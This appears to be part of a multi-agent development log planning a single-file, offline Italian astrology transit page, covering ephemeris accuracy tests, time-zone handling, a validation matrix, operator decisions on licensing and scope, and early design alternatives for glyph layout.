**Zero network (AC-02).** (i) No `<script src>`, `<link>`, `<img src=http>`, fonts or `fetch`. (ii) A meta CSP in the file: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'`. **Tested [RAN]:** under this CSP a `fetch('https://example.com/…')` was rejected and a `securitypolicyviolation` event with `connect-src` fired in both Edge and Chrome, and the 116 KB library still ran. So the CSP is a cheap *enforcement* of the zero-request rule (and gives the Destroyer a clean surface), but it is not *evidence*: my netlog capture attempt timed out, so the "zero requests in the network log" proof of AC-02 remains for Step 9 (DevTools Network tab, or `--log-net-log`). `'unsafe-inline'` is unavoidable in a single file, which is why the CSP cannot stop injected inline script; the page accepts no external content (all text set through `textContent`, never `innerHTML` with user data), which Step 6 may attack.

**Console health (AC-03).** I verified that a headless run with `--enable-logging=stderr` captures `console.error` and an uncaught exception from a page ("Uncaught Error: …") on stderr [RAN, Edge 157]. Step 9 can therefore run the page for 10 minutes, with the virtual clock budget or in real time, and grep stderr for errors, without DevTools.

**Error handling summary (AC-40, AC-12, Art. 17).** Three severities: *field error* (next to the field, chart not drawn), *banner* (computation/clock/storage failure, stale marker), *notice* (non-blocking warnings: DST ambiguity, plausibility, pre-1970, future rule). All three are visible; none swallows an exception without a message; `window.onerror` and `unhandledrejection` route to the banner.

### UX Coherence Check
**Applies:** Yes (re-run at Step 3 as the protocol requires; the structural options below are filtered by it)

**Trigger:** Q1, Q2, Q3, Q4 and Q5 are all "Yes" again, for the same reasons as Step 2, plus two new input-surface items that Step 2 did not list: the verification hook (AC-37) and the "ora sconosciuta" and house-system states.

**Findings:**
- **Q1 (P2): new inputs.** Date, time, place are independent facts and stay as inputs. Derivable and therefore *not* inputs: UTC offset, UTC instant, Asc/MC, houses, current instant, house-system choice (fixed to Placidus, named), orbs (fixed, displayed), ΔT. New candidate input introduced by the architecture: the DST-ambiguity choice (first/second occurrence). It is *not derivable* (only the user knows which one they were born in), so it is justified as a conditional, one-click control that appears only when the situation occurs (not a permanent field).
- **Q2 (P1): consistency.** (a) Zone vs place: one selection from the list sets coordinates and IANA zone together. (b) Manual path: zone and coordinates are independent; I **rejected** auto-deriving the zone from coordinates (the 73 KB point-in-polygon library mis-assigned Lampedusa and arguably Kashgar [RAN]); the residual inconsistency is covered by the AC-16 warning (3.5 h threshold, 14-point sample) and by AC-11. (c) Zone vs date (DST): derived by the resolver, never typed. (d) Stored data vs future tzdata: store only inputs, never derived offsets.
- **Q3 (P3): reachable inconsistent states.** Non-existent local time (rejected, with the two adjacent valid times offered); ambiguous local time (warned, both shown); lat/lon out of range; date out of 1900–2100 (AC-13); Placidus undefined above |φ|≈66.56° (reachable only via the manual path since no listed city is that far north [RECALLED for Reykjavík 64.1°N]); unknown time; **a verification instant left active** (state `verification` pins a red banner and suspends the real-time timer, so the page cannot silently stay on a frozen instant); **stale storage** (a stored record that no longer validates is discarded with a visible message, not silently repaired).
- **Q4 (P1): re-entry.** Current time from the device clock; birth data in `localStorage` (AC-18); the key is versioned and namespaced because other `file://` pages share the origin [RAN].
- **Q5 (P3): silent wrongness.** Biggest risks, each answered by a visible output: wrong zone/DST → AC-11 block plus AC-14/AC-16 notices; wrong device clock → AC-20 shows local and UTC, plus the sanity range check; unknown time → no Asc/MC/houses, Moon excluded, uncertainty shown (refinement of AC-17 proposed); library or ΔT drift → the page does not claim better than the stated accuracy (a visible "precisione: ≤0,1°" line is **not** added because it would be an unverifiable claim in the page; the verified figure lives in the cycle record, Art. 5); wrong glyph rendering → text labels always present (AC-58).

**Resolution:** each finding maps to a design element above (single place selection, resolver with gap/ambiguity states, versioned storage of inputs only, verification banner and timer suspension, AC-11 block) and none of the structural options below preserves a P1/P2/P3 violation. Option "derive zone from coordinates" was removed by the check (it creates a silent-wrong state at borders). No architecture is rejected *only* because of UX; the UX check removed one sub-option and constrained the storage and verification designs.

### Problem decomposition

| Component | Responsibility | Depends on | Interface (in → out) | Pure? |
|---|---|---|---|---|
| C1 Reference data (L0) | Names (Italian), glyph code points, orb table, aspect angles, keyword table, place list | none | constants | yes |
| C2 Ephemeris adapter (L1) | Tropical apparent geocentric longitude of date for 10 bodies; retrograde flag; sidereal time, obliquity; Asc/MC | embedded library | `(body, instantMs) → {lon, speed}`; `(instantMs, lat, lon) → {asc, mc, armc, eps}` | yes |
| C3 Houses (L1) | Placidus cusps or `undefined` | C2 | `(armc, eps, lat) → cusps[12] \| {status:'undefined'}` | yes |
| C4 Time resolver (L2) | Local civil time + IANA zone → UTC instant, status, candidates | `Intl` | `(tz, y,m,d,h,mi) → {kind, candidates[]}` | yes |
| C5 Engine (L3) | Natal chart; snapshot at an instant; all 10 × (10+2) pairs; aspect/orb/applying; sorting; ids | C1–C4 | `computeNatal(birth)`, `computeSnapshot(natal, instantMs)` | yes |
| C6 Describer (L4) | Italian description per triple from the keyword table | C1 | `describeTransit(t) → {text, nature}` | yes |
| C7 View (L5) | SVG wheel and table from one snapshot; legend; selection highlight; glyph de-overlap | C5, C6 | `render(snapshot, selection)` | DOM only |
| C8 App (L6) | Form, validation, storage, timer, visibility, banner, verification hook, selection state | all | events | impure (clock, storage, DOM) |

Direction: data flows C8 → C5 → (C2,C3,C4) → C1 and C5 → C6; C7 is a pure function of the snapshot; nothing in C1–C6 calls upward. Boundaries chosen so that every accuracy AC (22–31, 34) and every consistency AC (28–30, 32, 33, 54, 55) is testable **in Node without a browser** against fixtures, and so that the only code needing a real browser is C7/C8 (AC-47, 51, 56–61, 35, 38, 39).

**Applying/separating (AC-34).** Computed from the *relative angular speed*, not from a second ephemeris call: applying if |sep − aspect| decreases over the next minute. This needs `speed = lon(t+1 min) − lon(t)` for the transiting body (natal points are fixed). Retrograde (AC-31) comes from the same sign.

**Orb ordering (AC-44).** Sort by orb ascending, tie-break by (transiting body index, natal point index, aspect angle): deterministic, no randomness, stable across refreshes unless the data changes.

**Aspect detection (AC-28/29).** Straight from the AC: shortest arc in [0°, 180°]; `|sep − angle| ≤ orb` inclusive. Floating-point caveat for the Builder and for Step 9: the inclusive limit must be tested on values that are representable, or the comparison done with a tolerance of 1e-9° (otherwise an "exactly at the limit" fixture can flip on rounding). Orbs must be shown to 0.1° or arcminute (AC-30); the displayed value must be the same number used for the decision, rounded only for display.

### Descriptions (AC-32, AC-33): design only, no text written here

**Structure.** A single table `KEYWORDS` in L0: for each of the 10 bodies and 2 points: `{ nome, funzione (short noun phrase), tono: 'dinamico'|'stabilizzante'|'espansivo'|'trasformativo'|... , chiave: [2–3 phrases] }`; for each of the 5 aspects: `{ nome, natura: 'fluida'|'tesa'|'dipende', verbo (how the two functions relate) }`. `describeTransit` builds the sentence from slots: *[transiting body, nome + funzione] + [aspect verbo/natura] + [natal point, nome + funzione]* plus one clause for the aspect's nature, plus (for conjunctions) a tone derived from the two bodies' `tono` flags (this is how "conjunction depends on the bodies involved" is implemented without a separate 10×12 hand-written table). Because every output is a function of the triple and every slot is a table lookup, AC-32 is met by construction (the three names appear, and two different triples give different slot combinations; the Builder adds a uniqueness test over all 5 × 10 × 12 = 600 triples) and AC-33's traceability test is mechanical: for a given triple the script re-derives the expected slots from the table and checks the text contains them, instead of a human judging 15 triples.
**Size:** ≈ 22 entries × ≈200 B + 5 aspects × ≈120 B ≈ 5 KB [INFERRED].
**Which source?** AC-33 requires "a published source named in the cycle record". I looked for a licence-compatible one and **did not find one I can recommend**:
- Wikipedia (*Astrological aspect*, CC BY-SA 4.0 [READ]) gives the "easy/hard" classification of sextile, trine versus square, opposition, and says the conjunction depends on the planets [READ], but explicitly carries maintenance banners "needs clearer distinction between fact and fiction" and "needs more citations" [READ, May 2026], and CC BY-SA's ShareAlike would apply to the **adapted text** (derived work), i.e. the delivered page's description text would have to be offered under CC BY-SA 4.0 [READ, licence text]. That is workable but is a licensing decision for the operator.
- The Golden Pathway PDF of "Traditional Astrological Keywords" [READ] is copyrighted ("All rights reserved", 2020): not reusable.
- AstroFix glossary and GitHub/Hugging Face datasets found by search: either unclear licence, not traditional/standard, or not reviewed by me; the `dariusk/corpora` zodiac file is joke-flavoured keywords ("snobby", "petty") [READ] and is **not** suitable.
- A classical primary source (Ptolemy *Tetrabiblos*, public domain) predates the outer planets, and modern keywords for Uranus/Neptune/Pluto have no classical source [INFERRED].
**Recommendation to the operator (decision D5):** either (1) accept a keyword table that the Builder composes from *generic standard* astrological vocabulary and **names Wikipedia (CC BY-SA) as the cited source for the aspect natures and for body functions, with attribution and a CC BY-SA notice on the page**, or (2) supply your own source. I do not rely on my memory for any keyword content. Since A13 already says the interpretations are traditional/symbolic, whichever source is adopted is cited on the page in the same footer as AC-05.

### Approach A — Embedded `astronomy-engine` + own thin layers (recommended)
Embed the MIT `astronomy.browser.min.js` verbatim (116,424 B, hash recorded) for body longitudes, sidereal time and obliquity; write only: aspect engine, Asc/MC/Placidus (≈40–60 lines), time resolver (≈40 lines), describer, SVG view, app shell. Total file estimate ≈ 116 KB vendor + 15 KB places + 5 KB keywords + ≈40–60 KB own code [INFERRED] ≈ 180–200 KB.
**Evidence for:** measured against Horizons at 404 instants: planets ≤0.0052°, Moon ≤0.0218° (UT input, at the 2100 edge), 4.5× inside 0.1° [RAN]; at the real clock instant worst 0.0034° [RAN]; 0.18 ms per 10-body evaluation [RAN]; the library embedded and ran correctly under `file://` with a restrictive CSP in Edge 157 and Chrome 157 [RAN]; MIT licence compatible with a single-file bundle (the notice must be kept) [READ].
**Trade-offs:** (+) least own astronomy code, hence the fewest places to introduce an error (my own first VSOP Sun result was off by 100× until Horizons exposed my light-time bug [RAN]); (+) maintained, tested by its author against NOVAS/Horizons [READ]; (+) retrograde/speed available by finite differences; (−) the library is a black box of 116 KB (the Builder must not edit it; the hash makes tampering visible); (−) independence: the library is tested *against* Horizons, so a Horizons-only check is weaker evidence, mitigated by using Swiss Ephemeris as the second reference in Step 9 [RAN: Swiss and Horizons agree within 0.00065°]; (−) ΔT extrapolation after ~2030 is a model (Moon term, ≤0.022° [RAN]); (−) the vendored copy has no update path except by replacing the block.

### Approach B — Own truncated VSOP87D + Meeus (Moon, Pluto), data embedded
Embed ≈500 VSOP terms for 8 bodies (3e-5 cut, ≈17.5 KB [RAN]) plus Meeus ch.47 Moon (60 terms, ≈8.5 KB), Meeus ch.37 Pluto (≈7 KB), nutation (≈7.5 KB), all MIT in `astronomia` [READ] and written into the file as data; own light-time, aberration, nutation and precession code.
**Evidence for:** my prototype at the 1e-4 cut reached 0.035° on 404 samples and 0.054° on a 20,000-instant sweep vs full VSOP87D [RAN]; at 3e-5, 0.030° dense and 0.0285° on the 404 samples [RAN]; 0.87 ms per evaluation [RAN]; ≈50 KB total.
**Trade-offs:** (+) smaller than A (≈50 KB vs 116 KB) and fully understood, no black box; (+) accuracy tunable by the cut; (−) **more own astronomy code**: precession, nutation series, aberration, light-time, Pluto's own validity (1885–2099 [RECALLED]; the 40-instant test to 2102.0 showed 0.0009° [RAN]), each a place to be wrong; (−) the dense margin is only 3.4× at 3e-5 (1.8× at 1e-4) against 0.1°, versus ≥4.5× for A, with no independent dense sweep (the dense sweep was against full VSOP, the same theory); (−) the data would be extracted from a third-party npm file at build time: a manual step with a provenance risk the Builder must record. Rejected as the primary choice; remains the **fallback** if the operator objects to a 116 KB vendored black box.

### Approach C — JPL approximate Keplerian elements (Standish) + Meeus Moon/Pluto
Smallest code and data (≈2 KB of constants + ≈15 KB Moon/Pluto), the classic "simple" answer.
**Evidence against:** Table 1 is valid only to 2050 per JPL [READ]; my prototype shows Jupiter 0.175° and Saturn 0.338° errors (Saturn 0.225° up to 2050) [RAN], and JPL's own published Jupiter 400″/Saturn 600″ nominal heliocentric errors already reach 0.111°/0.167° [READ]. Table 2a/2b (valid 3000 BC–3000 AD): Saturn 0.381°, Jupiter 0.201°, Uranus 0.193° [RAN]. **Fails AC-22 for Jupiter and Saturn at the specified 0.1° and for Uranus/Neptune with Table 2; cannot cover 2050–2100 with Table 1.** Rejected outright on evidence; it would only be viable if the operator relaxed the tolerance to about 0.4° (which would let the 1° Moon orb flip often: that is A9's concern).

### Approach D — Precomputed tables from a reference ephemeris (rejected)
Sample Horizons or Swiss Ephemeris and embed Chebyshev/interpolation tables. Rejected: the Moon alone needs segments of a few days for 200 years, hundreds of KB [INFERRED]; and the data would come from the *same source as the AC-23 reference*, which destroys the independence of the check (Art. 20).

### Approach E — Compile Swiss Ephemeris to WASM and embed (rejected for shipping)
Arcsecond-level accuracy, but the packaged versions are GPL-3.0-or-later (`swisseph-wasm`) or AGPL/LGPL (`sweph`) [READ, `npm view`]: embedding would impose that licence on the whole file, and a base64 WASM blob adds size and a loading step (`WebAssembly.instantiate` from an inlined blob is possible but I did not test it under `file://`). Kept as the **Step 9 test reference only**, never shipped.

### Alternative architectures for the page (not only for the ephemeris)
**Layered pure core + one-snapshot view (chosen; described above).** Alternative **"direct DOM updates per transit"** (each module updates the wheel and the table independently from its own computation): rejected because it is exactly what makes AC-54/55 fail (two computations, two timestamps), and the extra identification attributes would have to be kept in sync by hand. Alternative **canvas rendering**: rejected above. Alternative **multi-file (separate JS/CSS)**: rejected by AC-01 (`file://` double-click, single file); ES modules do not load from `file://` in Chrome without a flag [RECALLED, standard behaviour, not tested here].

### Recommendation
**Approach A** for ephemeris, **layered pure core with one immutable snapshot and an SVG view** for structure, Placidus houses with explicit "undefined" state, time zone via `Intl`, place list from a bundled subset with IANA zones. Rationale in one chain: (1) 0.1° is feasible only with VSOP-class series (evidence, not preference); (2) between embedding a tested MIT library (A) and writing that astronomy ourselves (B), A has the larger measured margin (≥4.5× vs 1.8–3.4×) and less own code at the cost of 66 KB more; (3) the single-file requirement holds (tested); (4) the cost of being wrong is containable: B is a drop-in replacement of C2 behind the same interface `(body, instantMs) → lon`, so the choice is reversible at C2 only. **Confidence in this recommendation: Medium-High** (High on accuracy, Medium on rendering/collision unknowns).

**Should Step 4 (Explorer) run? Yes, recommended, narrowly scoped.** Reasons: the problem space has a genuinely open sub-question the Architect cannot settle alone, namely whether a *different first principle* exists for the dependency on the library (e.g. a much smaller dedicated Moon+planets-only extraction from `astronomy-engine`'s tables, or generating the keyword table differently), and the Step 1 diversity note says single-model steps that merely rephrase predecessors must be re-executed. The Explorer must be pointed at (a) how to meet AC-59 glyph de-overlap and AC-58 glyph risk, (b) any alternative to a vendored 116 KB blob, (c) UI alternatives to the "ora sconosciuta" model. Cost: one session. **Should Step 6 (Destroyer) run? Yes.** Adversarial and failure surfaces exist even for a local page: (i) *input surface* (HTML injection through place names/date strings if the Builder uses `innerHTML`), (ii) `localStorage` shared across all `file://` pages [RAN], so another page can overwrite or read the birth data (A privacy statement "nothing leaves the device" does not protect against same-origin reads by any other local HTML file), (iii) the verification hook as an unintended feature, (iv) the timer/clock edge cases (clock set to 1999 or 2150, leap seconds, DST change while the page is open), (v) CSP with `'unsafe-inline'`, (vi) tzdata differences between browsers. Step 1 asks for the decision to be reasoned: this is the reasoning.

### Validation matrix: what `memory/validation/validation_matrix.md` must contain before Step 7
Step 1 flagged that the file does not exist; I do not create it (outside my role and outside this append). The framework's `.swhouse/validation.yaml` template only lists a Python unit-test command (`python -m unittest discover -s tests`), which does not apply here (no `tests/` and no Python in the deliverable), so the matrix must be written for this project. Required content, per Art. 24:

| Target | How it is reached | Correctness confirmed by | Status on this machine |
|---|---|---|---|
| T1 Node unit tests of L0–L4 (pure core) | `node` 26.13.1 [RAN], ES module or CJS test file loading the same source as the HTML (the Builder must make the core loadable in both) | fixtures for AC-27–AC-30, AC-32, AC-33, AC-44; aspect tests at the orb limit; wrap-around; completeness vs a constructed fixture | Available |
| T2 Ephemeris accuracy (AC-22/23/24) | Script comparing the page's longitudes (via `Astr.verify` or the Node core) with **JPL Horizons** (`ssd.jpl.nasa.gov/api/horizons.api`, quantity 31, TLIST, TIME_TYPE TT or UT stated per query) and with **Swiss Ephemeris** (`sweph` 2.10.03, Moshier flag), ≥50 instants including the 4 AC-23 instants and the instant of the run | per-body maximum ≤0.1°; both references recorded with query string, retrieval date and time scale | Both reachable today [RAN]; needs network at Step 9 (not at runtime) |
| T3 Asc/MC/Placidus (AC-25/26) | Same script, Swiss Ephemeris `houses(jd, lat, lon, 'P')`; ≥3 locations incl. southern hemisphere, a >55°N one, and a polar-manual one; ≥100 random instants each | ≤0.1°; polar behaviour documented | Available [RAN] |
| T4 Time resolution (AC-11/14) | Node and **headless Edge/Chrome** (`--headless=new --dump-dom`) running the resolver; cross-check with Python `zoneinfo` | identical offsets and gap/ambiguous classification on the fixture list | Available [RAN] |
| T5 Zero network (AC-02) | Browser network log: Edge/Chrome DevTools Network tab or `--log-net-log`; **not yet demonstrated here** (my netlog attempt timed out) | zero request entries after load | **Open: PENDING until demonstrated** |
| T6 Console health (AC-03) | Headless run with `--enable-logging=stderr`, 10 min, grep stderr for `ERROR`/`Uncaught` | no matches; method proven to capture errors [RAN] | Available |
| T7 Rendering (AC-48–53, 56–61) | Headless screenshots at 1280×720 and 360×640 (`--screenshot --window-size`) read by an agent other than the Builder; SVG attribute checks via `--dump-dom` | visual observation plus DOM checks (angles within 1°, no bounding-box overlap) | Screenshots available [RAN]; **DevTools remote debugging is disabled by policy here** [RAN], so interactive tests (click/hover/Esc: AC-47, 51, 39) **cannot be automated on this machine** |
| T8 Interaction (AC-47/51/39/35/36/38) | Needs a browser-automation driver, or a human | | **PENDING_HUMAN** (Art. 16) unless the operator enables a driver; each needs: exact steps, expected output, named owner |
| T9 Firefox | Not installed | AC-01 lists Firefox | **PENDING_HUMAN** (the operator or a Firefox-equipped machine must open the file, check glyphs/no console errors) |
| T10 Contrast (AC-60) | Computed from the palette in Node (WCAG formula) plus a spot check with a tool | ≥4.5:1 | Available |
| T11 First-use timing (AC-19) | Stopwatch with a person | | PENDING_HUMAN |

Also required in the matrix: the **verifier identity** per Art. 20 (not the Builder; the Scientist plus an outsider-perspective completeness review for the UI), the **instants used for AC-36** (an orb boundary found by bisection on the core and then checked just before/after through `Astr.verify`), and the **NRC** note from Step 1 (no checklist exists; Step 10 should create the first one). The matrix must also record the reference tool versions used today (Horizons API 1.2, Swiss Ephemeris 2.10.03, Node 26.13.1, Edge 157.0.4341.60, Chrome 157.0.8103.51, astronomy-engine 2.1.19) so a later cycle can rerun the same checks.

### Risks (consolidated, with mitigation)
| # | Risk | Evidence/likelihood | Mitigation |
|---|---|---|---|
| R1 | Moon/ΔT drift at 2100 grows beyond margin | Moon 0.0218° max now [RAN]; A9 margin 4.5× | Test at the 2100-12-31 instant; if reference ΔT differs more, widen the test or state ΔT model in the page footer |
| R2 | Vendored library silently differs from the tested one | no update path | Record SHA-256 of the block in the cycle record; a test recomputes it |
| R3 | Emoji rendering of sign glyphs | Observed in Edge/Chrome [RAN] | U+FE0E + font stack; path fallback; Step 9 SVG check |
| R4 | Ascendant error from rounding birth time to the minute | ≤0.45°/min at 42°N, 10°/min at 66° [RAN] | Show "ora usata" with the seconds convention (00); document; AC-22/25 test the computation, not the user's knowledge |
| R5 | Wrong zone for births before 1970 or in zones with changed history | Unverified, flagged item 9 | Visible note, AC-11 block |
| R6 | `localStorage` shared by all local pages | Observed [RAN] | Versioned key; Step 6 considers it; state the privacy boundary honestly on the page |
| R7 | Automation limits on this machine hide interaction bugs | DevTools disabled [RAN] | PENDING_HUMAN blocks in the matrix; Node tests for all pure logic |
| R8 | Glyph de-overlap algorithm not prototyped | Unmeasured | Medium confidence; Explorer (Step 4) and Critic (Step 5) targeted at it |
| R9 | Keyword source licence (CC BY-SA) forces the descriptions' licence | [READ] licence text | Decision D5 before Step 7 |

### Decisions for the operator and items returning to Step 2
Decisions the Architect cannot take and Steps 5+ will treat as accepted unless the operator objects before Step 7:
- **D1 (ephemeris strategy).** Approve embedding a 116 KB MIT library (Approach A) rather than writing the astronomy (B). Both stay within the A2 "embedded library, no network" rule.
- **D2 (tolerance).** Confirm that A9 (0.1°) stands. I recommend no change.
- **D3 (house system).** Confirm Placidus, with Asc/MC/houses suppressed at |φ| ≥ 66.5°.
- **D4 (extra stricter behaviours).** Confirm that a non-existent local time is *rejected* (AC-14) and that pre-1970 births show a caution note.
- **D5 (descriptions' source).** Choose the keyword source/licence (CC BY-SA Wikipedia with attribution, or an operator-supplied source).
- **D6 (testing environment).** Decide how the interaction tests (T8) and Firefox (T9) will be performed: enable a driver, or accept PENDING_HUMAN blocks and name an owner.

Items needing the Product Owner to reopen Step 2 (small and explicit, nothing weakened): AC-23 (state the time scale per instant and the second reference), AC-14 (confirm rejection of non-existent times), AC-17 (compute for local noon and show per-body uncertainty), and one new Should-have (pre-1970 caution, item 9). AC-16's threshold is proposed as 3.5 h (my decision, as Step 2 delegated it).

**Cognitive-diversity self-check (Art. 3).** Step 3 follows Step 2 in a single-model deployment. This step adds information Step 2 did not have (measurements, a rejection of an ephemeris class, the emoji trap, the `file://` storage-sharing and iframe findings, the polar convention gap, the corrected ±7.6° Moon figure), so it is not a restatement; but the Architect's *design* choices (Approach A, SVG, snapshot flow) are ones I would expect another instance of the same model to reproduce, which is another reason to run Step 4 with an explicit instruction to start from a different first principle.

### Next step
Step 4 — EXPLORER (recommended, narrowly scoped as above), in a new session; then Step 5 — CRITIC. Before Step 7: create `memory/validation/validation_matrix.md` (VALIDATOR) and obtain or default the operator decisions D1–D6. This session did not start Step 4, did not close the cycle, did not commit, and created no files in `C:\projects\astr` other than this append.

## Operator decisions on D1–D6 (recorded by the Coordinator, 2026-11-15)

[COORDINATOR]: The operator answered the Architect's decisions after Step 3. Recorded as given; my notes are marked **Coordinator note**.

| ID | Operator answer | Effect on the cycle |
|----|-----------------|---------------------|
| D1 | Approved (embedding `astronomy-engine`) **as a first development only**. In a later phase the library must be separated out ("scorporata"). | Accepted. Constraint added: the library must stay behind the C2 ephemeris adapter interface `(body, instantMs) → lon` so that it can be moved out of the single file without touching C3–C8. A later relaxation of AC-01 (single file) is expected but is **not** part of this cycle. **Coordinator note:** the phrase "scorporarla" is read as "split the library out of the page file"; the operator did not say into what (separate file, package, other engine). |
| D2 | Confirmed: tolerance 0.1° (A9) stands. | Accepted. |
| D3 | Confirmed: Placidus, with Asc/MC/houses suppressed at \|φ\| ≥ 66.5°. | Accepted. |
| D4 | Confirmed: a non-existent local time is rejected; pre-1970 births show a caution note. | Accepted. |
| D5 | English Wikipedia is acceptable as the keyword source ("it is a local experiment"), **supplemented with the explanations and concepts of Antero Alli**. | Accepted in part. **Coordinator note (open, for Step 4/5):** (1) The Architect found that CC BY-SA from Wikipedia carries share-alike to the descriptions; the operator accepts this for a local experiment, which this record treats as acceptance of that consequence. (2) No source for Antero Alli's concepts has been identified, read or licence-checked in this cycle. Nothing about his work may be written from memory (Art. 5). It is not known here which of his works are relevant, whether they are under copyright (published books normally are), or whether his concepts can be used beyond short, attributed quotation or paraphrase. Step 4 is asked to establish this before Step 7. (3) The page must name both sources. |
| D6 | **Undecided.** "Non so decidere ora." | Default per the validation protocol: interaction tests (T8) and Firefox (T9) stay **PENDING_HUMAN**, with the operator as the named owner until he says otherwise. Not blocking for Steps 4–6; must be decided or accepted as PENDING_HUMAN before Step 9. |

**Items returning to Step 2 (Architect's proposals AC-23, AC-14, AC-17, new pre-1970 note).** The operator confirmed D4, which covers the AC-14 rejection and the pre-1970 note. He did **not** comment on the AC-23 clarification (time scale per instant, second reference) or the AC-17 refinement (local-noon natal chart with per-body uncertainty). **Coordinator note:** these two are therefore treated as accepted by default, not explicitly confirmed. Both are non-weakening, and the operator can still object.

**Order of work:** Step 4 (Explorer) next, as instructed by the operator.

### Next step
Step 4 — EXPLORER, in a new session. Then Step 5 — CRITIC. Before Step 7: `memory/validation/validation_matrix.md`.

## Operator revision of D5 (recorded by the Coordinator, 2026-11-15, after Step 4)

[COORDINATOR]: The operator changed his D5 answer after reading the Step 4 fact-finding. Verbatim: the Antero Alli supplement is **dropped for this first development phase**; it is to be kept in mind that he will later supply the sources to integrate Alli **in place of the Wikipedia solution**.

| ID | Final answer for this cycle | Effect |
|----|-----------------------------|--------|
| D5 (revised) | **English Wikipedia only** as the keyword source for this cycle. Antero Alli is **out of scope** for this development phase. Future intent: the operator supplies the sources and Alli's material replaces the Wikipedia-derived vocabulary in a later phase. | The Step 4 Part B open questions B5.1–B5.5 are **closed for this cycle: nothing to answer**. No Alli text is used, quoted or paraphrased. Explorer Alternative 8 ("Due voci") is therefore not required now, but its structure (descriptions behind a pluggable source, source named beside the text) is the seam that makes the later replacement cheap; the Critic and Builder are asked to keep that seam, without building the second voice. |

**Coordinator note.** "Wikipedia only" means the Architect's Step 3 option (1) for D5: an English-Wikipedia-derived keyword table with CC BY-SA 4.0 attribution and a share-alike notice on the page, accepted by the operator for a local experiment. The two-source conflict questions (B5.4, B5.5) no longer apply this cycle.

### Next step
Step 5 — CRITIC, in a new session.

## Step 4 — Explorer

[EXPLORER]: Divergent phase for cycle 001. I read Steps 1–3, the "Operator decisions on D1–D6" section, `agents/02-explorer.md`, the Step 4 section of the protocol, and Constitution Art. 3 and 5. Art. 3 asks the Explorer to start from premises different from the Architect's, so I did not restate Approach A or its options table. I assume Approach A's accuracy work stands. The ideas below start from other first principles. The Architect pointed me at three questions: (a) glyph de-overlap and the glyph trap, (b) alternatives to a vendored 116 KB blob that can be separated later (D1), (c) alternatives to "ora sconosciuta". Each is covered by at least one idea (see the coverage line after Alternative 8).

**Confidence:** N/A (divergent phase — feasibility is not evaluated here)
**Assumptions:** none required

**Evidence labelling in this Part A.** I did not fetch any source for Part A. Every idea is **my own invention or an analogy from general knowledge**. Where an idea leans on a named domain (hurricane forecast cones, phyllotaxis, patent drawings, Kepler), that is an analogy and nothing in it is a verified claim. The Constitution Art. 5 sourcing applies to Part B, which is separate.

**Operator taste respected by every alternative:** Italian UI and descriptions, transits highlighted and described **both** on the diagram **and** in a table, the diagram and the table showing the same set (AC-54). Alternative 8 is a provocation and says so.

### Alternative 1 — "Cancelli" (the natal chart as a field of gates; the transit is only a pointer)
**Technique:** Challenge ("why test every transiting body against every natal point on every tick?") followed by Inversion (swap what is fixed and what moves).
**Idea:** Approach A treats the problem as a *pairwise computation repeated each tick*. Start instead from the observation that the natal chart is a **fixed geometry**. When the natal data is accepted, derive once, for each natal point, the target longitudes of every aspect, with the orb window of each. Those windows are fixed **arcs on the wheel**. Draw them as a faint "gate ring": coloured arc segments, one per natal-point × aspect, styled by aspect (not by colour alone, AC-50). The live part is then only the 10 moving bodies. A transit is the event "a moving body sits inside a gate arc". Highlighting on the diagram is the arc lighting up plus a short bracket joining body and natal point. Spaghetti lines across the wheel (up to about 100) disappear from the default view; lines appear only for the selected transit. Data-structure consequence: store the gate arcs in a sorted interval index, so the per-tick work is a lookup of 10 longitudes and not 10 × 12 comparisons. That gain is trivial, and I do not claim it is the point. The point is that the orb becomes something the user can *see* as a width on the ring.
**Why it is worth considering:** it changes the visual language from "lines between glyphs" to "windows on a ring". The cluttered-line problem and part of the glyph-overlap problem then disappear, because the information moves from the centre of the wheel onto the rim.

### Alternative 2 — "Foglie su stelo" (glyph de-overlap by lanes, as in plant growth)
**Technique:** Biomimicry (leaf arrangement on a stem: nature avoids overlap by changing *height* instead of pushing neighbours sideways).
**Idea:** Answers AC-59. Approach A's de-overlap relaxes the angular positions of colliding glyphs iteratively and then draws leaders. Replace the sideways push with **radial lanes**. Every body keeps a **radial stem** at its true longitude from the ring outwards; the stem is exactly radial, so the true longitude is never in doubt (AC-49). The glyph hangs on the stem at a lane height chosen by a greedy lane assignment: sort by longitude, give each body the lowest lane in which no glyph within one glyph-width of arc is already placed. A cluster of 4 bodies within 8° simply forms a short staircase of 4 lanes. Lane count is bounded by the cluster size, there is no iteration and no convergence question, and the result is deterministic (same input → same layout, so no flicker across refreshes, AC-61). A "bush" of stems grows outward at crowded longitudes and the rest of the ring stays flat.
**Why it is worth considering:** it replaces a numerical relaxation that has not been prototyped (R8) with a rule that can be reasoned about on paper and tested with the same fixture the Architect proposed.

### Alternative 3 — "Tavola anatomica" (numbered callouts, as in patent drawings)
**Technique:** Random Entry (random concept drawn: *patent drawing / anatomical plate*; forced connection: how does a plate with 30 parts stay legible?).
**Idea:** Answers AC-58 and AC-59 from the other side. On the wheel, the transiting bodies carry **small numbered discs** (1–10), a fixed number per body that never changes. The natal points carry letters or numbers in a second style. The glyphs (sign and body symbols, the font risk of finding 7) move to a **legend strip and to the table's first column**, where space is not scarce and a missing glyph cannot hide the meaning, because the Italian name sits beside it. The wheel then stays legible even if a font falls back to emoji. The numbered discs are plain SVG circles with digits, with no font dependency beyond digits. The same numbers appear in the table's transit rows ("7 ☍ C"), which makes the diagram ↔ table correspondence (AC-54, AC-47, AC-51) something the user can read at a glance and not only something a script can verify. De-overlap for discs is easier than for glyphs (a disc has a fixed small size), and Alternative 2's lane rule applies unchanged.
**Why it is worth considering:** it removes the glyph-rendering trap from the critical path instead of mitigating it, and it gives the user a second, human-readable link between wheel and table.

### Alternative 4 — "Il cono" (an uncertainty-first model of birth time, replacing the binary "ora sconosciuta")
**Technique:** Analogies (the hurricane forecast cone: a track is drawn with a widening region instead of a single line, so uncertainty is part of the picture).
